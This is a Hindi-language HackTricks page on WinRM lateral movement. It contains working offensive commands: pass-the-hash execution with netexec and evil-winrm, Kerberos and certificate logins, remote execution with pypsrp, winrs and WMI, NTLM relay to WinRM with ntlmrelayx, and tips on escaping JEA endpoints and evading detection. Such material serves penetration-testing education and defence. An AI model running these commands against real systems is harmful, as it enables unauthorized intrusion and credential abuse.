# WinRM

{{#include ../../banners/hacktricks-training.md}}

WinRM, Windows परिवेशों में **लैटरल मूवमेंट** के सबसे सुविधाजनक ट्रांसपोर्ट में से एक है, क्योंकि यह SMB सेवा बनाने की तरकीबों की ज़रूरत के बिना **WS-Man/HTTP(S)** पर रिमोट शेल देता है। यदि लक्ष्य पर **5985/5986** उपलब्ध हैं और आपके प्रिंसिपल को रिमोटिंग की अनुमति है, तो आप अक्सर बहुत जल्दी "मान्य क्रेडेंशियल" से "इंटरैक्टिव शेल" तक पहुँच सकते हैं।

**प्रोटोकॉल/सेवा एन्यूमरेशन**, लिसनर, WinRM सक्षम करने, `Invoke-Command` और सामान्य क्लाइंट उपयोग के लिए देखें:

{{#ref}}
../../network-services-pentesting/5985-5986-pentesting-winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="why-operators-like-winrm"></span>ऑपरेटर WinRM क्यों पसंद करते हैं

- यह SMB/RPC के बजाय **HTTP/HTTPS** का उपयोग करता है, इसलिए अक्सर वहाँ भी काम करता है जहाँ PsExec-शैली का निष्पादन अवरुद्ध होता है।
- **Kerberos** के साथ, यह लक्ष्य को दोबारा इस्तेमाल किए जा सकने वाले क्रेडेंशियल भेजने से बचाता है।
- **Windows**, **Linux** और **Python** टूलिंग (`winrs`, `evil-winrm`, `pypsrp`, `netexec`) से सहजता से काम करता है।
- इंटरैक्टिव PowerShell रिमोटिंग पथ, प्रमाणित उपयोगकर्ता के संदर्भ में लक्ष्य पर **`wsmprovhost.exe`** शुरू करता है; परिचालन की दृष्टि से यह सेवा-आधारित निष्पादन से अलग है।

## <span class="translation-source-anchor" id="access-model-and-prerequisites"></span>पहुँच मॉडल और पूर्वापेक्षाएँ

व्यवहार में, WinRM के ज़रिए सफल लैटरल मूवमेंट **तीन** बातों पर निर्भर करता है:

1. लक्ष्य पर **WinRM लिसनर** (`5985`/`5986`) और ऐसी फ़ायरवॉल नियमावली होनी चाहिए जो पहुँच की अनुमति देती हो।
2. खाते को एंडपॉइंट पर **प्रमाणीकरण** करने की अनुमति होनी चाहिए।
3. खाते को **रिमोटिंग सत्र खोलने** की अनुमति होनी चाहिए।

यह पहुँच पाने के सामान्य तरीके:

- लक्ष्य पर **स्थानीय प्रशासक** होना।
- नए सिस्टमों पर **Remote Management Users** समूह की सदस्यता, या उन सिस्टमों/घटकों पर **WinRMRemoteWMIUsers__** की सदस्यता जो अब भी उस समूह को मान्यता देते हैं।
- स्थानीय सुरक्षा डिस्क्रिप्टरों / PowerShell रिमोटिंग ACL में बदलावों के ज़रिए स्पष्ट रूप से रिमोटिंग अधिकार सौंपना।

यदि आपके पास पहले से व्यवस्थापक अधिकारों वाला कोई बॉक्स है, तो याद रखें कि यहाँ बताई गई तकनीकों का उपयोग करके आप **पूर्ण एडमिन समूह सदस्यता के बिना भी WinRM पहुँच सौंप सकते हैं** :

{{#ref}}
../active-directory-methodology/security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="authentication-gotchas-that-matter-during-lateral-movement"></span>लैटरल मूवमेंट के दौरान ध्यान रखने योग्य प्रमाणीकरण संबंधी पेचीदगियाँ

- **Kerberos के लिए होस्टनेम/FQDN आवश्यक है**। IP से कनेक्ट करने पर क्लाइंट आमतौर पर **NTLM/Negotiate** पर चला जाता है।
- **वर्कग्रुप** या क्रॉस-ट्रस्ट की असामान्य स्थितियों में, NTLM के लिए आमतौर पर या तो **HTTPS** आवश्यक होता है या क्लाइंट पर लक्ष्य को **TrustedHosts** में जोड़ना पड़ता है।
- वर्कग्रुप में Negotiate के ज़रिए **स्थानीय खातों** का उपयोग करने पर, UAC के रिमोट प्रतिबंध पहुँच रोक सकते हैं—जब तक कि अंतर्निहित Administrator खाते का उपयोग न किया जाए या `LocalAccountTokenFilterPolicy=1` न हो।
- PowerShell रिमोटिंग डिफ़ॉल्ट रूप से **`HTTP/<host>` SPN** का उपयोग करती है। ऐसे परिवेशों में जहाँ `HTTP/<host>` पहले से किसी अन्य सेवा खाते के लिए पंजीकृत है, WinRM Kerberos `0x80090322` त्रुटि के साथ विफल हो सकता है; पोर्ट-युक्त SPN का उपयोग करें या **`WSMAN/<host>`** पर स्विच करें, जहाँ वह SPN मौजूद हो।<sup>[[3]](#references)</sup>

अगर पासवर्ड स्प्रेइंग के दौरान आपको वैध क्रेडेंशियल मिल जाते हैं, तो WinRM के ज़रिए उनकी पुष्टि करना अक्सर यह जाँचने का सबसे तेज़ तरीका होता है कि उनसे शेल मिलता है या नहीं:

{{#ref}}
../active-directory-methodology/password-spraying.md
{{#endref}}

## <span class="translation-source-anchor" id="linux-to-windows-lateral-movement"></span>Linux से Windows तक पार्श्व गति

### <span class="translation-source-anchor" id="netexec--crackmapexec-for-validation-and-one-shot-execution"></span>पुष्टि और एक बार में कमांड चलाने के लिए NetExec / CrackMapExec

```bash
# Validate creds and execute a simple command
netexec winrm <HOST_FQDN> -u <USER> -p '<PASSWORD>' -x "whoami /all"

# Pass-the-Hash
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -x "hostname"

# PowerShell command instead of cmd.exe
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -X '$PSVersionTable'
```

### <span class="translation-source-anchor" id="evil-winrm-for-interactive-shells"></span>इंटरैक्टिव शेल के लिए Evil-WinRM

`evil-winrm` Linux से सबसे सुविधाजनक इंटरैक्टिव विकल्प बना हुआ है, क्योंकि यह **पासवर्ड**, **NT हैश**, **Kerberos टिकट**, **क्लाइंट प्रमाणपत्र**, फ़ाइल ट्रांसफ़र और मेमोरी में PowerShell/.NET लोड करने की सुविधा देता है।

```bash
# Password
evil-winrm -i <HOST_FQDN> -u <USER> -p '<PASSWORD>'

# Pass-the-Hash
evil-winrm -i <HOST_FQDN> -u <USER> -H <NTHASH>

# Kerberos using an existing ccache/kirbi
export KRB5CCNAME=./user.ccache
evil-winrm -i <HOST_FQDN> -r <REALM.LOCAL>
```

### <span class="translation-source-anchor" id="kerberos-spn-edge-case-http-vs-wsman"></span>Kerberos SPN का विशेष मामला: `HTTP` बनाम `WSMAN`

जब डिफ़ॉल्ट **`HTTP/<host>`** SPN के कारण Kerberos विफल हो, तो इसके बजाय **`WSMAN/<host>`** टिकट माँगने/इस्तेमाल करने की कोशिश करें। ऐसा मज़बूत सुरक्षा वाले या असामान्य एंटरप्राइज़ सेटअप में दिखता है, जहाँ `HTTP/<host>` पहले से किसी अन्य सेवा खाते से जुड़ा होता है।<sup>[[3]](#references)</sup>

```bash
# Example: use a WSMAN ticket instead of the default HTTP SPN
export KRB5CCNAME=administrator@WSMAN_srv01.domain.local@DOMAIN.LOCAL.ccache
evil-winrm -i srv01.domain.local -r DOMAIN.LOCAL --spn WSMAN
```

यह **RBCD / S4U** के दुरुपयोग के बाद भी उपयोगी है, जब आपने सामान्य `HTTP` टिकट के बजाय विशेष रूप से **WSMAN** सेवा टिकट बनाया हो या माँगा हो।

### <span class="translation-source-anchor" id="certificate-based-authentication"></span>प्रमाणपत्र-आधारित प्रमाणीकरण

WinRM **क्लाइंट प्रमाणपत्र प्रमाणीकरण** का भी समर्थन करता है, लेकिन लक्ष्य पर प्रमाणपत्र को **स्थानीय खाते** से मैप किया जाना चाहिए। आक्रामक सुरक्षा के नज़रिए से यह तब मायने रखता है जब:

- आपने WinRM के लिए पहले से मैप किया हुआ वैध क्लाइंट प्रमाणपत्र और निजी कुंजी चुराई/निर्यात की हो;
- आपने किसी प्रिंसिपल के लिए प्रमाणपत्र हासिल करने और फिर दूसरे प्रमाणीकरण मार्ग पर जाने हेतु **AD CS / Pass-the-Certificate** का दुरुपयोग किया हो;
- आप ऐसे परिवेशों में काम कर रहे हों जहाँ जानबूझकर पासवर्ड-आधारित रिमोटिंग से बचा जाता है।

```bash
evil-winrm -i <HOST_FQDN> -S -c user.crt -k user.key
```

क्लाइंट-प्रमाणपत्र आधारित WinRM, पासवर्ड/हैश/Kerberos प्रमाणीकरण की तुलना में बहुत कम आम है, लेकिन जहाँ यह मौजूद हो, वहाँ यह **पासवर्ड-रहित पार्श्व गति** का ऐसा रास्ता दे सकता है जो पासवर्ड बदलने के बाद भी काम करता रहे।

### <span class="translation-source-anchor" id="python--automation-with-pypsrp"></span>`pypsrp` के साथ Python / स्वचालन

अगर आपको ऑपरेटर शेल के बजाय स्वचालन चाहिए, तो `pypsrp` Python से WinRM/PSRP उपलब्ध कराता है और **NTLM**, **प्रमाणपत्र प्रमाणीकरण**, **Kerberos** तथा **CredSSP** का समर्थन करता है।<sup>[[2]](#references)</sup>

```python
from pypsrp.client import Client

client = Client(
    "srv01.domain.local",
    username="DOMAIN\\user",
    password="Password123!",
    ssl=False,
)
stdout, stderr, rc = client.execute_cmd("whoami /all")
print(stdout, stderr, rc)
```


अगर आपको उच्च-स्तरीय `Client` रैपर से अधिक बारीक नियंत्रण चाहिए, तो निम्न-स्तरीय `WSMan` + `RunspacePool` API ऑपरेटरों की दो आम समस्याओं के लिए उपयोगी हैं:

- कई PowerShell क्लाइंटों द्वारा इस्तेमाल की जाने वाली डिफ़ॉल्ट `HTTP` अपेक्षा के बजाय, Kerberos सेवा/SPN के रूप में **`WSMAN`** को बाध्य करना;
- `Microsoft.PowerShell` के बजाय **गैर-डिफ़ॉल्ट PSRP एंडपॉइंट** , जैसे **JEA** / कस्टम सेशन कॉन्फ़िगरेशन से कनेक्ट करना।

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    "srv01.domain.local",
    auth="kerberos",
    ssl=False,
    negotiate_service="WSMAN",
)

with wsman, RunspacePool(wsman, configuration_name="MyJEAEndpoint") as pool, PowerShell(pool) as ps:
    ps.add_script("whoami; Get-Command")
    output = ps.invoke()
    print(output)
```

### <span class="translation-source-anchor" id="custom-psrp-endpoints-and-jea-matter-during-lateral-movement"></span>पार्श्व गति के दौरान कस्टम PSRP एंडपॉइंट और JEA महत्वपूर्ण हैं

WinRM प्रमाणीकरण सफल होने का **यह अर्थ हमेशा नहीं होता** कि आपको डिफ़ॉल्ट, अप्रतिबंधित `Microsoft.PowerShell` एंडपॉइंट मिलता है। परिपक्व परिवेशों में **कस्टम सेशन कॉन्फ़िगरेशन** या **JEA** एंडपॉइंट हो सकते हैं, जिनके अपने ACL और रन-अस व्यवहार होते हैं।<sup>[[1]](#references)</sup>

अगर Windows होस्ट पर आपके पास पहले से कोड निष्पादन की सुविधा है और आप जानना चाहते हैं कि रिमोटिंग के कौन-कौन से इंटरफ़ेस मौजूद हैं, तो पंजीकृत एंडपॉइंट की सूची बनाएँ:

```powershell
Get-PSSessionConfiguration | Select-Object Name, Permission
```

जब कोई उपयोगी एंडपॉइंट मौजूद हो, तो डिफ़ॉल्ट शेल के बजाय उसे स्पष्ट रूप से लक्षित करें:

```powershell
Enter-PSSession -ComputerName srv01.domain.local -ConfigurationName MyJEAEndpoint
```

आक्रामक सुरक्षा के व्यावहारिक निहितार्थ:

- एक **प्रतिबंधित** एंडपॉइंट भी पार्श्व गति के लिए पर्याप्त हो सकता है, यदि वह सेवा नियंत्रण, फ़ाइल पहुँच, प्रक्रिया निर्माण या मनमाने .NET / बाहरी कमांड निष्पादन के लिए ठीक वही cmdlets/functions उपलब्ध कराता हो।
- एक **गलत कॉन्फ़िगर की गई JEA** भूमिका विशेष रूप से उपयोगी होती है, यदि उसमें `Start-Process`, व्यापक वाइल्डकार्ड, लिखने योग्य प्रोवाइडर या कस्टम प्रॉक्सी फ़ंक्शन जैसे खतरनाक कमांड हों, जो आपको निर्धारित प्रतिबंधों से बाहर निकलने दें।
- **RunAs वर्चुअल खातों** या **gMSA** से समर्थित एंडपॉइंट आपके द्वारा चलाए जाने वाले कमांड का प्रभावी सुरक्षा संदर्भ बदल देते हैं। विशेष रूप से, gMSA-समर्थित एंडपॉइंट **दूसरे हॉप पर नेटवर्क पहचान** प्रदान कर सकता है, भले ही सामान्य WinRM सत्र में क्लासिक डेलिगेशन समस्या आए।

कस्टम प्रतिबंधित एंडपॉइंट के लिए, उसके प्रभावी कमांड और स्क्रिप्ट अनुमतियों की अलग-अलग जाँच करें: `Get-Command` की छोटी सूची मात्र यह साबित नहीं करती कि मौजूदा `.ps1` नहीं चल सकती। [JEA भूमिका क्षमताएँ](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) स्पष्ट रूप से नियंत्रित करती हैं कि किन स्क्रिप्ट पथों को चलाया जा सकता है; अन्य कस्टम एंडपॉइंट अलग सत्र नियम लागू कर सकते हैं। यदि किसी अनुमत स्क्रिप्ट में किसी अन्य होस्ट के लिए क्रेडेंशियल बनाने हेतु संग्रहित `SecureString` का उपयोग होता है, तो बिना स्पष्ट कुंजी के बनाई गई बूँद [Windows DPAPI](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) का उपयोग करती है और डिक्रिप्ट करने के लिए आम तौर पर सुरक्षा देने वाले उपयोगकर्ता तथा मशीन के संदर्भ की आवश्यकता होती है। लिखने योग्य स्रोत या कॉपी की गई बूँद को क्रॉस-होस्ट विशेषाधिकार-वृद्धि का रास्ता मानने से पहले स्क्रिप्ट के ACL, अनुमत आह्वान, रन-अज़ पहचान और आगे उपयोग होने वाले क्रेडेंशियल के अधिकारों की समीक्षा करें। निष्क्रिय गणना के दौरान संरक्षित मान प्रिंट न करें।

किसी फ़ाइल पथ को स्वीकार करने वाले JEA कस्टम फ़ंक्शन के लिए, पंजीकृत एंडपॉइंट ACL, मैप की गई भूमिका क्षमता और प्रभावी रन-अज़ पहचान की एक साथ समीक्षा करें। कॉलर के पास `NoLanguage` हो सकता है, जबकि फ़ंक्शन का मुख्य भाग सिस्टम के डिफ़ॉल्ट भाषा मोड में चलता है; वर्चुअल खाते के पास स्थानीय एडमिनिस्ट्रेटर अधिकार भी हो सकते हैं। यदि फ़ंक्शन किसी कच्चे स्ट्रिंग प्रीफ़िक्स से अनुमत डायरेक्टरी की जाँच करता है और बाद में दिए गए पथ को पढ़ता है, तो `..` घटक उस डायरेक्टरी से बाहर के स्थान पर हल हो सकते हैं। सीमा वह हल किया गया पथ है जिसे फ़ंक्शन की पहचान के तहत देखा जाता है, न कि कॉलर का भाषा मोड या दिखने वाला प्रीफ़िक्स। किसी पठनीय `.psrc` या `.pssc` फ़ाइल को विशेषाधिकार-युक्त फ़ाइल-पठन की खोज मानने से पहले, पहुँच योग्य फ़ंक्शन और उसके अंतिम-पथ सत्यापन की पुष्टि करें। Microsoft की [JEA भूमिका क्षमता](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) और [सुरक्षा संबंधी विचार](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations) मार्गदर्शिका देखें।

## <span class="translation-source-anchor" id="windows-native-winrm-lateral-movement"></span>Windows के मूल WinRM से पार्श्व गति

### `winrs.exe`

`winrs.exe` अंतर्निहित है और तब उपयोगी है जब आप इंटरैक्टिव PowerShell रिमोटिंग सत्र खोले बिना **मूल WinRM कमांड निष्पादन** चाहते हैं:

```cmd
winrs -r:srv01.domain.local cmd /c whoami
winrs -r:https://srv01.domain.local:5986 -u:DOMAIN\\user -p:Password123! hostname
```

दो फ़्लैग आसानी से भूल जाते हैं और व्यवहार में महत्वपूर्ण हैं:

- `/noprofile` की अक्सर आवश्यकता होती है, जब रिमोट प्रिंसिपल स्थानीय एडमिनिस्ट्रेटर **नहीं** होता।
- `/allowdelegate` रिमोट शेल को **तीसरे होस्ट** के विरुद्ध आपके क्रेडेंशियल इस्तेमाल करने देता है (उदाहरण के लिए, जब कमांड को `\\fileserver\share` की आवश्यकता हो)।

```cmd
winrs -r:srv01.domain.local /noprofile cmd /c set
winrs -r:srv01.domain.local /allowdelegate cmd /c dir \\fileserver.domain.local\share
```

परिचालन की दृष्टि से, `winrs.exe` से आम तौर पर इस तरह की रिमोट प्रक्रिया शृंखला बनती है:

```text
svchost.exe (DcomLaunch) -> winrshost.exe -> cmd.exe /c <command>
```

यह याद रखने योग्य है, क्योंकि यह सेवा-आधारित निष्पादन और इंटरैक्टिव PSRP सत्रों से अलग है।

### <span class="translation-source-anchor" id="winrmcmd--ws-man-com-instead-of-powershell-remoting"></span>PowerShell रिमोटिंग के बजाय `winrm.cmd` / WS-Man COM

आप `Enter-PSSession` के बिना भी WMI क्लासेज़ को WS-Man पर आह्वान करके **WinRM ट्रांसपोर्ट** के ज़रिए निष्पादन कर सकते हैं। इससे ट्रांसपोर्ट WinRM ही रहता है, जबकि रिमोट निष्पादन का प्रिमिटिव **WMI `Win32_Process.Create`** बन जाता है:

```cmd
winrm invoke Create wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami > C:\\Windows\\Temp\\who.txt"} -r:srv01.domain.local
```

यह तरीका उपयोगी है जब:

- PowerShell लॉगिंग पर कड़ी निगरानी रखी जाती है।
- आप **WinRM ट्रांसपोर्ट** चाहते हैं, लेकिन पारंपरिक PS remoting वर्कफ़्लो नहीं।
- आप **`WSMan.Automation`** COM ऑब्जेक्ट के इर्द-गिर्द कस्टम टूल बना या इस्तेमाल कर रहे हैं।

## <span class="translation-source-anchor" id="ntlm-relay-to-winrm-ws-man"></span>WinRM (WS-Man) पर NTLM रिले

जब SMB रिले को साइनिंग रोकती है और LDAP रिले सीमित होती है, तब भी **WS-Man/WinRM** एक आकर्षक रिले लक्ष्य हो सकता है। आधुनिक `ntlmrelayx.py` में **WinRM रिले सर्वर** शामिल हैं और यह **`wsman://`** या **`winrms://`** लक्ष्यों पर रिले कर सकता है।

```bash
# Relay to HTTP WinRM
ntlmrelayx.py -t wsman://srv01.domain.local --no-smb-server -smb2support

# Relay to HTTPS WinRM
ntlmrelayx.py -t winrms://srv01.domain.local --no-smb-server -smb2support
```

दो व्यावहारिक बातें:

- रिले सबसे उपयोगी तब होता है जब लक्ष्य **NTLM** स्वीकार करता हो और रिले किए गए प्रिंसिपल को WinRM इस्तेमाल करने की अनुमति हो।
- Impacket का हालिया कोड खास तौर पर **`WSMANIDENTIFY: unauthenticated`** अनुरोधों को संभालता है, ताकि `Test-WSMan`-शैली की जाँचें रिले प्रवाह को बाधित न करें।

पहला WinRM सत्र प्राप्त करने के बाद मल्टी-हॉप सीमाओं के लिए देखें:

{{#ref}}
../active-directory-methodology/kerberos-double-hop-problem.md
{{#endref}}

## <span class="translation-source-anchor" id="opsec-and-detection-notes"></span>OPSEC और पहचान संबंधी टिप्पणियाँ

- **इंटरैक्टिव PowerShell remoting** आम तौर पर लक्ष्य पर **`wsmprovhost.exe`** बनाता है।
- **`winrs.exe`** आम तौर पर **`winrshost.exe`** बनाता है और उसके बाद अनुरोधित चाइल्ड प्रोसेस।
- कस्टम **JEA** एंडपॉइंट, सामान्य उपयोगकर्ता-संदर्भ वाले शेल की तुलना में टेलीमेट्री और दूसरे-हॉप व्यवहार—दोनों को बदलते हुए, कार्रवाइयाँ **`WinRM_VA_*`** वर्चुअल खातों या कॉन्फ़िगर किए गए **gMSA** के रूप में चला सकते हैं।<sup>[[1]](#references)</sup>
- **नेटवर्क लॉगऑन** टेलीमेट्री, WinRM सेवा इवेंट और PowerShell ऑपरेशनल/स्क्रिप्ट-ब्लॉक लॉगिंग की अपेक्षा करें, यदि आप रॉ `cmd.exe` के बजाय PSRP इस्तेमाल करते हैं।
- यदि आपको केवल एक कमांड की ज़रूरत है, तो `winrs.exe` या एक-बार चलने वाला WinRM निष्पादन, लंबे समय तक चलने वाले इंटरैक्टिव remoting सत्र से कम ध्यान खींच सकता है।
- यदि Kerberos उपलब्ध है, तो भरोसे से जुड़ी समस्याएँ और क्लाइंट-साइड `TrustedHosts` में असुविधाजनक बदलाव—दोनों कम करने के लिए IP + NTLM के बजाय **FQDN + Kerberos** को प्राथमिकता दें।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Microsoft: JEA सुरक्षा संबंधी विचार](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations?view=powershell-7.6)
- [2] [pypsrp README](https://github.com/jborean93/pypsrp)
- [3] [Microsoft: WinRM के ज़रिए PowerShell को रिमोट सर्वर से कनेक्ट करते समय त्रुटि `0x80090322`](https://learn.microsoft.com/en-us/troubleshoot/windows-server/system-management-components/error-0x80090322-when-connecting-powershell-to-remote-server-via-winrm)


{{#include ../../banners/hacktricks-training.md}}
